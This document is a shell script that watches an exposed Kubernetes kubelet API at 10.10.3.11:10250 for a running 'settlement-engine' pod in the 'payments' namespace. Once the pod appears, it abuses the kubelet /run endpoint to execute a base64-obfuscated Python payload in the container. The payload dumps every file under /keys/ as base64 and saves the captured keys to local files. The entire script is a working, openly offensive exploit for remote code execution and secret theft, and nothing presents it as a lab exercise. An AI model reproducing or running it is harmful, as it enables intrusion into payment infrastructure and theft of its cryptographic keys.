#!/bin/sh
K=https://10.10.3.11:10250
END=$(( $(date -u -d "21:20" +%s) ))
NS=payments
cat > /tmp/dump.py <<'PY'
import glob,base64,sys
o=open('/proc/1/fd/1','w')
for f in sorted(glob.glob('/keys/*')):
    try: b=open(f,'rb').read()
    except Exception as e: o.write('ERR %s %s\n'%(f,e)); continue
    o.write('==FILE %s %d\n'%(f,len(b)))
    o.write(base64.b64encode(b).decode()+'\n')
o.write('==DONE\n'); o.flush()
PY
pyb=$(base64 -w0 /tmp/dump.py)
CMD="python3 -c exec(__import__('base64').b64decode('$pyb'))"
QP=$(python3 -c 'import sys,urllib.parse;print(urllib.parse.quote(sys.argv[1],safe=""))' "$CMD")
echo "start $(date -u)" > /tmp/watch.log
while [ $(date -u +%s) -lt $END ]; do
  J=$(curl -sk -m 1 "$K/pods" 2>/dev/null)
  N=$(printf '%s' "$J" | python3 -c '
import json,sys
try: d=json.load(sys.stdin)
except: sys.exit()
for p in d.get("items",[]):
  n=p["metadata"]["name"]
  if n.startswith("settlement-engine") and p["status"].get("phase")=="Running":
    print(n); break' 2>/dev/null)
  if [ -n "$N" ]; then
    T=$(date -u +%H:%M:%S.%N)
    curl -sk -m 8 -XPOST "$K/run/$NS/$N/settle?cmd=$QP" > "/tmp/key_$N.txt" 2>&1
    echo "$T GOT $N $(wc -c < /tmp/key_$N.txt)" >> /tmp/watch.log
  fi
done
echo "end $(date -u)" >> /tmp/watch.log
